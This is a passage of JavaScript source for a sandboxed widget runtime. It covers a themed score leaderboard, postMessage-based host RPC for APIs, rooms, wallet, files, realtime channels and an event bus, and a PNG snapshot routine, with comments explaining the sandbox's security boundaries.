function scoresEsc(s){ return String(s == null ? '' : s).replace(/[&<>"']/g, (c) => ({ '&':'&amp;', '<':'&lt;', '>':'&gt;', '"':'&quot;', "'":'&#39;' })[c]); }
// A ready-made board in the app's colours: tabs (all time / this week), the top
// N with avatar, name, @handle and score, then the viewer's own place. Returns
// { refresh, setPeriod, destroy }; call refresh() after a submit to redraw.
function scoresRender(el, opts){
  opts = opts || {};
  if (!el || typeof el.appendChild !== 'function') throw new Error('ctx.scores.render: pass an element');
  const lang = scoresLang(), T = Object.assign({}, SCORE_TEXT[lang], opts.labels || {});
  const nf = (() => { try { return new Intl.NumberFormat(lang); } catch(e){ return { format: String }; } })();
  const fmt = typeof opts.format === 'function' ? opts.format : (n) => nf.format(n);
  const limit = scoresLimit(opts.limit != null ? opts.limit : 10);
  let period = scoresPeriod(opts), alive = true, seq = 0;
  const box = document.createElement('div'); box.className = 'nx-scores';
  const style = document.createElement('style');
  function css(){
    const c = (currentTheme && currentTheme.colors) || {}, dark = !!(currentTheme && currentTheme.dark);
    const tx = c.text || (dark ? '#e5e5e5' : '#171717'), ac = c.accent || (dark ? '#3b82f6' : '#2563eb'), ln = c.grid || (dark ? '#262626' : '#e5e5e5');
    style.textContent = '.nx-scores{--nx-tx:' + tx + ';--nx-ac:' + ac + ';--nx-ln:' + ln + ';color:var(--nx-tx);font:15px/1.35 system-ui,-apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,sans-serif;font-variant-numeric:tabular-nums;text-align:left;padding:12px;box-sizing:border-box}'
      + '.nx-scores .nx-h{display:flex;align-items:center;justify-content:space-between;gap:8px;margin:0 0 8px}'
      + '.nx-scores .nx-t{font-size:12.5px;font-weight:700;letter-spacing:.06em;text-transform:uppercase;opacity:.65;margin:0}'
      + '.nx-scores .nx-tabs{display:inline-flex;gap:2px;padding:2px;border-radius:999px;background:color-mix(in srgb,var(--nx-tx) 8%,transparent)}'
      + '.nx-scores .nx-tab{all:unset;cursor:pointer;font-size:12px;font-weight:700;padding:5px 10px;border-radius:999px;opacity:.7}'
      + '.nx-scores .nx-tab[aria-selected=true]{background:var(--nx-ac);color:#fff;opacity:1}'
      + '.nx-scores ol{list-style:none;margin:0;padding:0}'
      + '.nx-scores li{display:flex;align-items:center;gap:10px;min-height:38px;padding:3px 6px;border-radius:12px}'
      + '.nx-scores li.me{background:color-mix(in srgb,var(--nx-ac) 14%,transparent);color:var(--nx-ac)}'
      + '.nx-scores .nx-r{width:26px;text-align:right;font-weight:800;opacity:.6;flex:none}'
      + '.nx-scores .nx-a{position:relative;width:28px;height:28px;border-radius:50%;flex:none;display:grid;place-items:center;font-size:11px;font-weight:800;color:#fff;background:var(--nx-ac);overflow:hidden}'
      + '.nx-scores .nx-a img{position:absolute;inset:0;width:100%;height:100%;object-fit:cover;display:block}'
      + '.nx-scores .nx-n{flex:1;min-width:0;display:flex;flex-direction:column;line-height:1.15}'
      + '.nx-scores .nx-n b,.nx-scores .nx-n small{white-space:nowrap;overflow:hidden;text-overflow:ellipsis}'
      + '.nx-scores .nx-n b{font-size:14.5px;font-weight:700}'
      + '.nx-scores .nx-n small{font-size:12px;opacity:.6}'
      + '.nx-scores .nx-s{font-weight:800;font-size:15px}'
      + '.nx-scores .nx-me{margin-top:8px;padding:9px 12px;border-radius:12px;border:1px solid var(--nx-ln);font-size:13.5px;font-weight:600;display:flex;justify-content:space-between;gap:8px}'
      + '.nx-scores .nx-note{font-size:13px;opacity:.65;padding:6px 2px;margin:0}';
  }
  css();
  const onTheme = () => css();
  themeCbs.push(onTheme);
  el.appendChild(style); el.appendChild(box);
  function initials(n){ const p = String(n || '?').trim().split(/\\s+/); return ((p[0] || '?')[0] + (p[1] ? p[1][0] : '')).toUpperCase(); }
  function row(e){
    return '<li class="' + (e.me ? 'me' : '') + '"><span class="nx-r">' + scoresEsc(nf.format(e.rank)) + '</span>'
      + '<span class="nx-a">' + scoresEsc(initials(e.name)) + (e.avatar ? '<img alt="" src="' + scoresEsc(e.avatar) + '">' : '') + '</span>'
      + '<span class="nx-n"><b>' + scoresEsc(e.name || T.player) + '</b>' + (e.handle ? '<small>@' + scoresEsc(e.handle) + '</small>' : '') + '</span>'
      + '<span class="nx-s">' + scoresEsc(fmt(e.score)) + '</span></li>';
  }
  function draw(b){
    const head = '<div class="nx-h"><p class="nx-t">' + scoresEsc(opts.title || T.title) + '</p>' + (opts.tabs === false ? '' : '<div class="nx-tabs" role="tablist"><button class="nx-tab" role="tab" data-p="all" aria-selected="' + (period === 'all') + '">' + scoresEsc(T.all) + '</button><button class="nx-tab" role="tab" data-p="week" aria-selected="' + (period === 'week') + '">' + scoresEsc(T.week) + '</button></div>') + '</div>';
    if (!b || b.available === false){ box.innerHTML = head + '<p class="nx-note">' + scoresEsc(T.off) + '</p>'; return; }
    let html = head;
    if (b.stale) html += '<p class="nx-note">' + scoresEsc(T.stale) + '</p>';
    html += b.top && b.top.length ? '<ol>' + b.top.map(row).join('') + '</ol>' : '<p class="nx-note">' + scoresEsc(T.empty) + '</p>';
    const me = b.me;
    if (!me) html += '<div class="nx-me">' + scoresEsc(T.signedOut) + '</div>';
    else if (me.rank == null) html += '<div class="nx-me">' + scoresEsc(T.unranked) + '</div>';
    else html += '<div class="nx-me"><span>' + scoresEsc(T.you.replace('{rank}', nf.format(me.rank)).replace('{total}', nf.format(me.total))) + '</span><span>' + scoresEsc(T.best) + ' <b>' + scoresEsc(fmt(me.best)) + '</b></span></div>';
    box.innerHTML = html;
    // A blocked or broken avatar falls back to the initials under it.
    box.querySelectorAll('.nx-a img').forEach((img) => img.addEventListener('error', () => img.remove()));
  }
  box.addEventListener('click', (ev) => {
    const t = ev.target && ev.target.closest ? ev.target.closest('[data-p]') : null;
    if (t) handle.setPeriod(t.getAttribute('data-p'));
  });
  function refresh(){
    if (!alive) return Promise.resolve(null);
    const mine = ++seq;
    return scoresBoard({ period, limit }).then(
      (b) => { if (alive && mine === seq) draw(b); return b; },
      () => { if (alive && mine === seq) draw(null); return null; }
    );
  }
  const handle = {
    refresh,
    setPeriod(p){ period = p === 'week' ? 'week' : 'all'; return refresh(); },
    destroy(){
      if (!alive) return;
      alive = false;
      const i = themeCbs.indexOf(onTheme); if (i >= 0) themeCbs.splice(i, 1);
      const j = cleanups.indexOf(handle.destroy); if (j >= 0) cleanups.splice(j, 1);
      try { style.remove(); box.remove(); } catch(e){}
    }
  };
  cleanups.push(handle.destroy);
  refresh();
  return handle;
}
const scores = {
  submit: (score) => scoresSubmit(score),
  board: (opts) => scoresBoard(opts || {}),
  top: (limit, opts) => {
    if (limit && typeof limit === 'object'){ opts = limit; limit = limit.limit; }
    return scoresBoard(Object.assign({}, opts || {}, { limit: limit != null ? limit : 10 })).then((b) => (b && Array.isArray(b.top)) ? b.top : []);
  },
  me: (opts) => scoresBoard(opts || {}).then((b) => (b && b.me) ? b.me : null),
  render: (el, opts) => scoresRender(el, opts)
};
// ctx.api — calling a widget's published HTTP API (its own, or someone else's).
//
// This document has no useful network of its own against our origin: it carries
// no allow-same-origin, so a fetch() to us arrives with a null Origin and NO
// cookies, and every authenticated tier would refuse it. The HOST makes the
// call, with the viewer's real session, and hands back the result.
//
// The widget names PARTS (user / widget / controller / endpoint), never a URL:
// the host builds the address itself, so widget code cannot point this at
// /api/vault or any other app route and have it called with the viewer's
// credentials.
function apiRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'api:request', reqId, method, params }, '*');
  });
}
const api = {
  // ctx.api.get('alice/btc-tracker/quotes/latest', { symbol: 'EUR_USD' })
  get: (path, params) => apiRequest('get', { path, params: params || {} }),
  post: (path, body) => apiRequest('post', { path, body: body || {} }),
  // This widget's OWN api: 'quotes/latest' — the host resolves who and which.
  self: (path, params) => apiRequest('self', { path, params: params || {} }),
  selfPost: (path, body) => apiRequest('selfPost', { path, body: body || {} }),
  // What this widget publishes, so code can adapt instead of guessing.
  info: () => apiRequest('info', {})
};
// ctx.room — the shared live board of a PUBLIC widget. Same postMessage-RPC
// shape as usage above; the host resolves every call against the widget's
// lineage id and the viewer's audience standing — this document never sees
// either. Realtime deliveries (shared-key changes, ephemeral events, the
// presence roster) arrive as 'room:deliver' messages and fan out to the local
// handler registries below.
function roomRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'room:request', reqId, method, params }, '*');
  });
}
let roomSubscribed = false;
const roomEventHandlers = new Map();
let roomChangeHandlers = [];
let roomMemberHandlers = [];
function roomEnsureSubscribed(){ if (!roomSubscribed){ roomSubscribed = true; parent.postMessage({ __nexow:true, type:'room:subscribe' }, '*'); } }
function roomOn(event, cb){
  if (typeof cb !== 'function') return () => {};
  let set = roomEventHandlers.get(event); if(!set){ set = new Set(); roomEventHandlers.set(event, set); }
  set.add(cb); roomEnsureSubscribed();
  return () => { const s = roomEventHandlers.get(event); if(s) s.delete(cb); };
}
function roomOnChange(cb){ if (typeof cb !== 'function') return () => {}; roomChangeHandlers.push(cb); roomEnsureSubscribed(); return () => { const i = roomChangeHandlers.indexOf(cb); if (i >= 0) roomChangeHandlers.splice(i, 1); }; }
function roomOnMembers(cb){ if (typeof cb !== 'function') return () => {}; roomMemberHandlers.push(cb); roomEnsureSubscribed(); return () => { const i = roomMemberHandlers.indexOf(cb); if (i >= 0) roomMemberHandlers.splice(i, 1); }; }
function roomDeliver(m){
  if (m.kind === 'event'){ const set = roomEventHandlers.get(m.event); if(set) set.forEach(cb => { try{ cb(m.payload, m.from || null); }catch(e){ console.error(e); } }); }
  else if (m.kind === 'change'){ roomChangeHandlers.forEach(cb => { try{ cb(m.item); }catch(e){ console.error(e); } }); }
  else if (m.kind === 'members'){ roomMemberHandlers.forEach(cb => { try{ cb(m.members || []); }catch(e){ console.error(e); } }); }
}
const room = {
  info: () => roomRequest('info', {}),
  get: (key) => roomRequest('get', { key }),
  list: (opts) => roomRequest('list', opts || {}),
  put: (key, value) => roomRequest('put', { key, value }),
  delete: (key) => roomRequest('delete', { key }),
  send: (event, payload) => roomRequest('send', { event, payload }),
  members: () => roomRequest('members', {}),
  on: roomOn,
  onChange: roomOnChange,
  onMembers: roomOnMembers
};
// ctx.wallet — every call round-trips to the host, which owns the one-time
// address consent, the per-transaction approval sheet (rendered OUTSIDE this
// iframe) and the actual signing wallet. This document can neither see keys
// nor fake an approval.
function walletRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'wallet:request', reqId, method, params }, '*');
  });
}
const wallet = {
  address: () => walletRequest('address', {}),
  proposeTransfer: (params) => walletRequest('proposeTransfer', params || {})
};
// ctx.backend.call / ctx.app.me / ctx.db.query / ctx.realtime.subscribe — the
// APP surface of a widget that ships app.json + backend/. Same postMessage-RPC
// shape as the members above, with one difference in the reply: the host answers
// { ok:true, result } or { ok:false, error }, and ONLY ok:false rejects. That is
// what lets an environmental state (nothing deployed, signed out, not a member)
// resolve to the call's empty value (null / false / [] / an empty page) while a
// backend error — the route threw, an unknown route, a bad query — reaches the
// widget as a rejection it must render. The host resolves which deployment this
// copy targets and calls it with the viewer's session; this document never sees
// a deployment id, a channel topic or a URL.
function appRpc(type, fields){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage(Object.assign({ __nexow:true, type: type, reqId: reqId }, fields), '*');
  });
}
const backend = {
  // ctx.backend.call('quote', { symbol }) -> api.quote(req, ctx) in backend/index.js
  call: (name, input) => appRpc('backend:call', { name: name, input: input === undefined ? null : input })
};
const app = {
  me: () => appRpc('app:request', { method: 'me', params: {} }),
  join: () => appRpc('app:request', { method: 'join', params: {} }),
  members: (opts) => appRpc('app:request', { method: 'members', params: opts || {} }),
  target: () => appRpc('app:request', { method: 'target', params: {} })
};
const db = {
  // ctx.db.query('orders', { where: { status: 'open' }, sort: '-createdAt', limit: 50, cursor })
  query: (collection, q) => appRpc('db:query', { collection: collection, q: q || {} })
};
// ctx.realtime.subscribe — per-channel handler sets. The FIRST handler on a channel
// asks the host to acquire its socket (realtime:subscribe), the LAST removal releases
// it (realtime:unsubscribe); the host fans 'realtime:event' messages back here.
// Nothing is replayed: a widget that renders state re-reads it with ctx.db.query in
// ctx.onResume, because events published while it was paused are gone.
const realtimeHandlers = new Map();
function realtimeSubscribe(channel, handler){
  if (typeof channel !== 'string' || !channel || typeof handler !== 'function') return () => {};
  let set = realtimeHandlers.get(channel);
  if (!set){ set = new Set(); realtimeHandlers.set(channel, set); parent.postMessage({ __nexow:true, type:'realtime:subscribe', channel: channel }, '*'); }
  set.add(handler);
  let off = false;
  return () => {
    if (off) return; off = true;
    const s = realtimeHandlers.get(channel); if (!s) return;
    s.delete(handler);
    if (s.size === 0){ realtimeHandlers.delete(channel); parent.postMessage({ __nexow:true, type:'realtime:unsubscribe', channel: channel }, '*'); }
  };
}
function realtimeDeliver(m){
  const set = realtimeHandlers.get(m.channel); if (!set) return;
  set.forEach(cb => { try{ cb(m.event, m.payload, m.from || null, typeof m.at === 'number' ? m.at : Date.now()); }catch(e){ console.error(e); } });
}
// ctx.realtime.publish — a member's own message on a channel the manifest opens to
// members. Caps are checked HERE first so the rejection names the problem before
// anything crosses the boundary; the host checks them again and decides whether the
// send applies (signed in, deployed, a member, a members channel) — false otherwise.
function realtimePublish(channel, event, payload){
  if (typeof event !== 'string' || !event || event.length > 64) return Promise.reject(new Error('ctx.realtime.publish: event must be 1–64 characters'));
  let body = null;
  try { const encoded = JSON.stringify(payload === undefined ? null : payload); if (encoded === undefined) throw 0; if (encoded.length > 8192) return Promise.reject(new Error('ctx.realtime.publish: payload exceeds 8192 bytes')); body = JSON.parse(encoded); }
  catch (e) { return Promise.reject(new Error('ctx.realtime.publish: payload must be JSON-serializable')); }
  return appRpc('realtime:publish', { channel: channel, event: event, payload: body });
}
// ctx.realtime.presence — per-channel roster handlers, the subscribe shape: the FIRST
// handler asks the host to present this viewer (realtime:presence), the LAST removal
// withdraws them (realtime:unpresence). The host pushes 'realtime:roster' on every
// change; a handler added later gets the last roster at once.
const presenceHandlers = new Map();
const presenceLast = new Map();
function realtimePresence(channel, handler){
  if (typeof channel !== 'string' || !channel || typeof handler !== 'function') return () => {};
  let set = presenceHandlers.get(channel);
  if (!set){ set = new Set(); presenceHandlers.set(channel, set); parent.postMessage({ __nexow:true, type:'realtime:presence', channel: channel }, '*'); }
  else if (presenceLast.has(channel)){ const last = presenceLast.get(channel); setTimeout(() => { const s = presenceHandlers.get(channel); if (s && s.has(handler)) { try{ handler(last.slice()); }catch(e){ console.error(e); } } }, 0); }
  set.add(handler);
  let off = false;
  return () => {
    if (off) return; off = true;
    const s = presenceHandlers.get(channel); if (!s) return;
    s.delete(handler);
    if (s.size === 0){ presenceHandlers.delete(channel); presenceLast.delete(channel); parent.postMessage({ __nexow:true, type:'realtime:unpresence', channel: channel }, '*'); }
  };
}
function presenceDeliver(m){
  const set = presenceHandlers.get(m.channel); if (!set) return;
  const members = Array.isArray(m.members) ? m.members : [];
  presenceLast.set(m.channel, members);
  set.forEach(cb => { try{ cb(members.slice()); }catch(e){ console.error(e); } });
}
const realtime = { subscribe: realtimeSubscribe, publish: realtimePublish, presence: realtimePresence };
const data = {
  history: (params) => request('history', params),
  account: (params) => request('account', params),
  positions: (params) => request('positions', params),
  order: (params) => request('order', params),
  closePosition: (params) => request('closePosition', params),
  query: (params) => request('query', params),
  sheet: (params) => request('sheet', params),
  sheetTabs: (params) => request('sheetTabs', params),
  collections: (params) => request('collections', params),
  collection: (params) => request('collection', params),
  search: (params) => request('search', params),
  retrieve: (params) => request('retrieve', params),
  scroll: (params) => request('scroll', params),
  count: (params) => request('count', params),
  upsert: (params) => request('upsert', params),
  delete: (params) => request('delete', params),
  feed: (params) => request('feed', params),
  optionsChain: (params) => request('optionsChain', params),
  economy: (params) => request('economy', params),
  venueGet: (params) => request('venueGet', params),
  scrape: (params) => request('scrape', params),
  customApi: (params) => request('customApi', params),
  http: (params) => request('http', typeof params === 'string' ? { url: params } : params),
  // Fetch a BINARY asset and hand back a blob: URL any loader can consume — a .glb/
  // .gltf model, a .wasm module, a font, a zip. It exists because the two other paths
  // both fail on bytes: ctx.image()/ctx.video() enforce an image/media content-type,
  // and ctx.data.http() decodes as UTF-8, which mangles every invalid sequence into
  // U+FFFD and yields a corrupt file that fails LATER, inside the loader, as a
  // confusing parse error about a file that was perfectly fine.
  asset: async function(params){
    var p = typeof params === 'string' ? { url: params } : (params || {});
    var res = await request('http', { url: p.url, as: 'binary', cacheSeconds: p.cacheSeconds, timeoutMs: p.timeoutMs });
    var b64 = (res && res.base64) || '';
    var raw = atob(b64);
    var bytes = new Uint8Array(raw.length);
    for (var i = 0; i < raw.length; i++) bytes[i] = raw.charCodeAt(i);
    var url = URL.createObjectURL(new Blob([bytes], { type: (res && res.contentType) || 'application/octet-stream' }));
    // Revoked with the widget, not left to the page's lifetime — a widget that
    // re-renders on every tick would otherwise leak one object URL per load.
    cleanups.push(function(){ URL.revokeObjectURL(url); });
    return url;
  },
  subscribe: (params, cb) => {
    const subId = ++subSeq; subs.set(subId, cb);
    parent.postMessage({ __nexow:true, type:'data:subscribe', subId, params }, '*');
    return () => { subs.delete(subId); parent.postMessage({ __nexow:true, type:'data:unsubscribe', subId }, '*'); };
  }
};
const embed = {
  media: (params) => embedRequest('media', params),
  web: (params) => embedRequest('web', params),
  camera: (params) => embedRequest('camera', params || {}),
  pc: (params) => embedRequest('pc', params || {}),
  phone: (params) => embedRequest('phone', params || {}),
  file: (path) => embedRequest('file', typeof path === 'string' ? { path: path } : (path || {})),
  clear: () => embedRequest('clear', {})
};
// ctx.files (v44) — the widget's own uploaded files. Same postMessage-RPC shape as store;
// the host resolves paths against the tree it is running and does every write.
// Surface: ctx.files.list, ctx.files.url, ctx.files.read, ctx.files.pick, ctx.files.save,
// ctx.files.remove, ctx.files.open, ctx.files.onChange, ctx.files.onDrop — and
// ctx.embed.file (above) to show one in the host's viewer.
function filesRequest(method, params){
  return new Promise((resolve, reject) => {
    const reqId = ++reqSeq; pending.set(reqId, { resolve, reject });
    parent.postMessage({ __nexow:true, type:'files:request', reqId, method, params }, '*');
  });
}
var FILE_ACCEPT = { image: 'image/*', video: 'video/*', audio: '.mp3,audio/mpeg', pdf: '.pdf,application/pdf', word: '.docx', excel: '.xlsx,.xls,.csv' };
var fileObjectUrls = new Map();
var fileChangeCbs = new Set();
var fileDropCbs = new Set();
function filesAccept(a){
  const list = Array.isArray(a) ? a : (typeof a === 'string' && a ? a.split(',') : []);
  return list.map(function(x){ x = String(x).trim(); return FILE_ACCEPT[x] || x; }).filter(Boolean).join(',');
}
function filesBlobUrl(path, bytes, mime){
  const prev = fileObjectUrls.get(path); if (prev) { try { URL.revokeObjectURL(prev); } catch(e){} }
  const u = URL.createObjectURL(new Blob([bytes], { type: mime || '' }));
  fileObjectUrls.set(path, u);
  return u;
}
const files = {
  list: () => filesRequest('list', {}),
  url: (path) => filesRequest('url', { path: String(path || '') }).then(function(r){
    if (r && typeof r.url === 'string') return r.url;
    if (r && r.bytes) return filesBlobUrl(String(path), r.bytes, r.mime);
    throw new Error('ctx.files.url: no file at ' + path);
  }),
  read: (path, opts) => filesRequest('read', { path: String(path || '') }).then(function(r){
    const as = opts && opts.as;
    if (!r || !r.bytes) throw new Error('ctx.files.read: no file at ' + path);
    if (as === 'text') return new TextDecoder().decode(r.bytes);
    if (as === 'blob') return new Blob([r.bytes], { type: r.mime || '' });
    return r.bytes;
  }),
  pick: (opts) => new Promise(function(resolve, reject){
    opts = opts || {};
    const input = document.createElement('input');
    input.type = 'file';
    if (opts.multiple) input.multiple = true;
    const accept = filesAccept(opts.accept);
    if (accept) input.accept = accept;
    input.style.cssText = 'position:fixed;left:-9999px;top:0;width:1px;height:1px;opacity:0';
    (document.body || document.documentElement).appendChild(input);
    let done = false;
    function finish(list){
      if (done) return; done = true; input.remove();
      if (!list.length) { resolve([]); return; }
      filesRequest('add', { files: list }).then(resolve, reject);
    }
    input.addEventListener('change', function(){ finish(input.files ? Array.from(input.files) : []); }, { once: true });
    input.addEventListener('cancel', function(){ finish([]); }, { once: true });
    input.click();
  }),
  save: (path, data, opts) => {
    let blob;
    if (data instanceof Blob) blob = data;
    else if (typeof data === 'string') blob = new Blob([data], { type: 'text/plain' });
    else blob = new Blob([data]);
    return filesRequest('save', { path: String(path || ''), blob: blob, name: opts && opts.name ? String(opts.name) : '' });
  },
  remove: (path) => filesRequest('remove', { path: String(path || '') }),
  open: (path, opts) => filesRequest('open', { path: String(path || ''), edit: !!(opts && opts.edit) }),
  onChange: (cb) => { fileChangeCbs.add(cb); return () => fileChangeCbs.delete(cb); },
  onDrop: (cb) => {
    fileDropCbs.add(cb);
    if (fileDropCbs.size === 1) filesRequest('dropTarget', { on: true }).catch(function(){});
    return () => {
      if (!fileDropCbs.delete(cb)) return;
      if (!fileDropCbs.size) filesRequest('dropTarget', { on: false }).catch(function(){});
    };
  }
};
// Inter-widget event bus (widget mode). emit() forwards to the host, which routes
// it through any Links; deliveries from the host fan out to local on() handlers.
const busHandlers = new Map();
// The trace id of the delivery currently being handled, or ''. Anything this document
// emits while it is set is CAUSED by that delivery, so the tag rides along and the host
// can continue the same propagation instead of starting a new one that bounces back.
// Set around the synchronous handler run only: an emit after an await is a new action
// as far as this document can tell, and the host has its own fallback for that case.
var currentTrace = '';
function withTrace(trace, fn){
  const prev = currentTrace;
  currentTrace = typeof trace === 'string' ? trace : '';
  try { fn(); } finally { currentTrace = prev; }
}
function fanout(set, payload){
  if(!set) return;
  set.forEach(cb => { try{ cb(payload); }catch(e){ console.error(e); } });
}
// v42: deliveries that arrive before anything subscribed to their topic. The host posts
// them from the moment this frame says 'ready' — before init, before the module is even
// imported — so the boot window is exactly when a handler is missing. Latest value per
// topic only (a wire carries state, and the newest state is the one that matters), held
// until the first ctx.on() for it or until PARK_GRACE_MS after boot settles; after that
// a topic nobody subscribed to is one this widget does not handle, and is dropped as
// before. Bounded so a frame that never boots cannot grow it.
var parkedBus = new Map();
var parkUntil = Infinity;
const PARK_GRACE_MS = 3000;
function busOn(topic, cb){
  let set = busHandlers.get(topic); if(!set){ set = new Set(); busHandlers.set(topic, set); }
  set.add(cb);
  const held = parkedBus.get(topic);
  if (held) {
    parkedBus.delete(topic);
    // A microtask, not inline: render() is still running, and every handler it registers
    // for this topic in the same pass should see the value, not just the first.
    queueMicrotask(() => withTrace(held.trace, () => fanout(busHandlers.get(topic), held.payload)));
  }
  return () => { const s = busHandlers.get(topic); if(s) s.delete(cb); };
}
function busEmit(topic, payload){ parent.postMessage({ __nexow:true, type:'bus:emit', topic, payload, trace: currentTrace }, '*'); }
function busDeliver(topic, payload, trace){
  const set = busHandlers.get(topic);
  if (set && set.size) { withTrace(trace, () => fanout(set, payload)); return; }
  if (Date.now() > parkUntil) { parkedBus.clear(); return; }
  if (!parkedBus.has(topic) && parkedBus.size >= 64) return;
  parkedBus.set(topic, { payload, trace });
}
// Link mode: handlers keyed by which side (A/B) the event comes from.
const linkHandlers = { A: new Map(), B: new Map() };
// A wire's module is imported asynchronously, so its handlers do not exist for the
// first tick of the frame's life. Events that arrive in that window are QUEUED rather
// than dropped — otherwise the event that made the user create the wire is exactly the
// one it misses. Bounded: a wire that never boots must not grow this forever.
var linkReady = false;
var linkQueue = [];
function linkOn(side, topic, cb){
  const map = linkHandlers[side]; let set = map.get(topic); if(!set){ set = new Set(); map.set(topic, set); }
  set.add(cb); return () => { const s = map.get(topic); if(s) s.delete(cb); };
}
function linkSend(to, topic, payload){ parent.postMessage({ __nexow:true, type:'link:out', to, topic, payload, trace: currentTrace }, '*'); }
function linkDispatch(from, topic, payload, trace){
  const map = linkHandlers[from];
  withTrace(trace, () => fanout(map && map.get(topic), payload));
}
function linkIn(from, topic, payload, trace){
  if(!linkReady){ if(linkQueue.length < 200) linkQueue.push([from, topic, payload, trace]); return; }
  linkDispatch(from, topic, payload, trace);
}
function flushLinkQueue(){
  linkReady = true;
  const q = linkQueue; linkQueue = [];
  for (const e of q) linkDispatch(e[0], e[1], e[2], e[3]);
}
function showError(err){
  const root = document.getElementById('root'); root.innerHTML='';
  const pre = document.createElement('pre');
  pre.textContent = 'Widget error: ' + (err && err.message ? err.message : String(err));
  pre.style.cssText = 'color:#f87171;font:12px/1.4 ui-monospace,monospace;padding:8px;white-space:pre-wrap;';
  root.appendChild(pre);
  parent.postMessage({ __nexow:true, type:'error', message: String(err && err.message || err) }, '*');
}
// Snapshot the rendered widget (#root) to a PNG so the host can offer "Download
// image". The opaque-origin sandbox means the host can't read our DOM, so the
// capture must run HERE and the pixels are posted back out. html-to-image is
// pulled from the same CDN widgets use for their own libs; skipFonts avoids the
// @font-face fetches the CSP's connect-src:'none' would block (system fonts
// render fine). pixelRatio bakes in devicePixelRatio × the widget's zoom so the
// image matches what's on screen. Canvas-backed charts are inlined by the lib.
//
// html-to-image inlines <img> by fetch()-ing their src, so an image can only make it
// into the PNG if this document is actually allowed to fetch that URL.
//
// data:/blob: need no network at all. Our own origin is now reachable too (connect-src
// allows it, and the proxies answer with access-control-allow-origin) — which is what
// puts ctx.image() photos and ctx.map tiles back into the capture. Before that, a
// screenshot of a map or photo widget came out with those regions blank, since every
// one of those URLs was skipped here.
//
// Everything else still fails, so it stays skipped rather than spamming "Refused to
// connect because it violates ... connect-src" for a widget that used a raw external
// <img> src (which was already broken on screen for the same reason).
function captureUrlAllowed(url){
  if (!url) return true;
  var s = String(url);
  if (s.startsWith('data:') || s.startsWith('blob:')) return true;
  return !!appOrigin && s.startsWith(appOrigin + '/');
}
function captureNodeAllowed(node){
  var t = node && node.tagName;
  if (!t) return true;
  if (t === 'IFRAME' || t === 'VIDEO' || t === 'AUDIO' || t === 'OBJECT' || t === 'EMBED') return false;
  if (t === 'IMG' || t === 'SOURCE' || t === 'USE' || t === 'IMAGE') {
    var src = node.currentSrc || node.src || (node.href && (node.href.baseVal || node.href)) || '';
    if (src && !captureUrlAllowed(src)) return false;
  }
  return true;
}
async function capture(reqId, opts){
  const root = document.getElementById('root');
  try {
    // ORDERING INVARIANT: nothing may trigger a module load before boot() has had its
    // chance to install the import map — a module loaded first would lock the map out.
    // In practice a capture:request can only follow 'ready' → 'init', but the guard
    // makes that a property of this file rather than of the host's message order.
    if (!booted) throw new Error('capture requested before the widget booted');
    const mod = await import('https://esm.sh/html-to-image@1');
    const toPng = mod.toPng || (mod.default && mod.default.toPng);
    if (typeof toPng !== 'function') throw new Error('html-to-image unavailable');
    var w = root.offsetWidth || 1, h = root.offsetHeight || 1;
    var reqPr = (opts && opts.pixelRatio) || 1;
    // HARD memory guard: cap the output raster so a large widget or high-DPR
    // capture can never allocate a canvas big enough to OOM (and crash / close)
    // the renderer. Both the requested ratio AND the source area are bounded.
    var MAX_PIXELS = 4194304; // 2048*2048
    var prByArea = Math.sqrt(MAX_PIXELS / (w * h));
    var pr = Math.max(0.1, Math.min(reqPr, prByArea, 3));
    const dataUrl = await toPng(root, {
      pixelRatio: pr,
      backgroundColor: (opts && opts.backgroundColor) || undefined,
      skipFonts: true,
      cacheBust: false,
      // Skip nodes html-to-image can't safely rasterize, and media whose URL
      // would force a connect-src-blocked fetch (see captureUrlAllowed).
      filter: captureNodeAllowed
    });
    parent.postMessage({ __nexow:true, type:'capture:result', reqId, dataUrl, width: w, height: h }, '*');
  } catch(err){
    parent.postMessage({ __nexow:true, type:'capture:result', reqId, error: String(err && err.message || err) }, '*');
  }
}
// Persisted runtime state. boot() seeds it from the init message; setState merges
// in place (so ctx.state never goes stale) and forwards the whole object up to the
// host, which debounces the write to IndexedDB.
let widgetState = {};
function setState(patch){ if(patch && typeof patch === 'object'){ Object.assign(widgetState, patch); parent.postMessage({ __nexow:true, type:'state:set', state: widgetState }, '*'); } }
// Live theme. boot() seeds it; a 'theme:update' message mutates it IN PLACE (so a
// widget reading ctx.theme later sees current colors) and fires onThemeChange
// callbacks so widgets can repaint without the iframe being rebuilt.
let currentTheme = {}; let themeCbs = [];
// Callbacks fired when the widget's screen is shown again after being paused
// off-screen — see the host bridge's resumeData() and ctx.onResume.
let resumeCbs = [];
// The mirror: fired when the screen goes off-view, plus the flag ctx.paused reads.
let pauseCbs = [];
let screenPaused = false;
// True once the current callback list has been told about screenPaused. boot()
// clears the list, so the flag has to clear with it and be set again when the
// fresh callbacks are actually invoked (replayPause, or a later data:pause).
let pauseNotified = false;
function setTheme(t){ for (const k in currentTheme) delete currentTheme[k]; if (t && typeof t === 'object') Object.assign(currentTheme, t); }
// The host's own origin, seeded from the init message. Static for the iframe's
// whole lifetime (does not change on a code regeneration), so it lives outside
// boot() rather than being re-threaded through it every time.
let appOrigin = '';
function ctxImage(url){ return appOrigin + '/api/connections/image?u=' + encodeURIComponent(url == null ? '' : String(url)); }
function ctxVideo(url){ return appOrigin + '/api/connections/video?u=' + encodeURIComponent(url == null ? '' : String(url)); }
// ctx.audio() is ctx.video()'s twin, not a second proxy: one streaming route serves
// both, since an <audio> element and a <video> element make the identical ranged GET
// and the route validates the response's own content-type either way. It gets its own
// name because "wrap your mp3 with ctx.video()" is guessable by nobody, and audio was
// unreachable for exactly that long.
function ctxAudio(url){ return ctxVideo(url); }
// A URL TEMPLATE (literal {z}/{x}/{y} tokens, not substituted here) — Leaflet's
// L.tileLayer() does the per-tile substitution itself. The key never appears here:
// it's attached server-side by /api/maps/tile. 'dark' rides along as a flag, not a
// style id — the sandbox never learns the actual dark-variant id, the tile proxy
